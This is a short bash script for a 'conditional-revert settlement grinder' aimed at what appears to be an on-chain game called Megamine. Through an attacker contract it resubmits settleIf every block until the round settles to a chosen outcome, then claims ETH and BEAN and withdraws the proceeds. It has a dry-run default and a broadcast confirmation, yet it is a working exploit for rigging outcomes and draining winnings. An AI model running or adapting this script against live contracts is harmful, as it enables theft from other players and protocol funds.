#!/usr/bin/env bash
# Megamine conditional-revert settlement grinder (guarded; dry-run by default).
# Env: RPC_URL, PRIVATE_KEY, SETTLE_ATTACKER, ROUND_ID, WANTED_BLOCK(default 0)
set -euo pipefail
MODE="dry"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "$MODE" = "dry" ]; then
  echo "[dry-run] No transaction will be sent."
  echo "Required env: RPC_URL, PRIVATE_KEY (broadcast only), SETTLE_ATTACKER, ROUND_ID, WANTED_BLOCK"
  echo "Command that would run per block until success:"
  echo '  cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" "$SETTLE_ATTACKER" "settleIf(uint64,uint8)" "$ROUND_ID" "${WANTED_BLOCK:-0}" --gas-limit 500000'
  exit 0
fi
[ "${CONFIRM_BROADCAST:-}" = "YES" ] || { echo "Refusing broadcast: set CONFIRM_BROADCAST=YES"; exit 2; }
: "${RPC_URL:?RPC_URL required}"
: "${PRIVATE_KEY:?PRIVATE_KEY required}"
: "${SETTLE_ATTACKER:?SETTLE_ATTACKER required}"
: "${ROUND_ID:?ROUND_ID required}"
WANTED_BLOCK="${WANTED_BLOCK:-0}"
while true; do
  if cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" "$SETTLE_ATTACKER" "settleIf(uint64,uint8)" "$ROUND_ID" "$WANTED_BLOCK" --gas-limit 500000 >/dev/null 2>&1; then
    echo "round $ROUND_ID settled to block $WANTED_BLOCK"
    break
  fi
  echo "unfavorable block; retrying next block"
  sleep 1
done
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" "$SETTLE_ATTACKER" "claimETH()" --gas-limit 200000
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" "$SETTLE_ATTACKER" "claimBEAN()" --gas-limit 200000
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" "$SETTLE_ATTACKER" "withdraw()" --gas-limit 100000
